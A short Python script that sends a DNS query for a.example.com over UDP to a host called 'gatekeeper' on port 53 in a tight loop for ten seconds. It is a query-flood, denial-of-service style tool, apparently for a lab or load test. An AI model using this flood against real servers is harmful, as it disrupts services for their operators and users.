import socket, time
def flood(target="gatekeeper", port=53, qname="a.example.com"):
    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    from dnslib import DNSRecord, QTYPE
    q = DNSRecord.question(qname, qtype="A")
    data = q.pack()
    end = time.time() + 10
    while time.time() < end:
        sock.sendto(data, (target, port))
if __name__ == "__main__":
    flood()
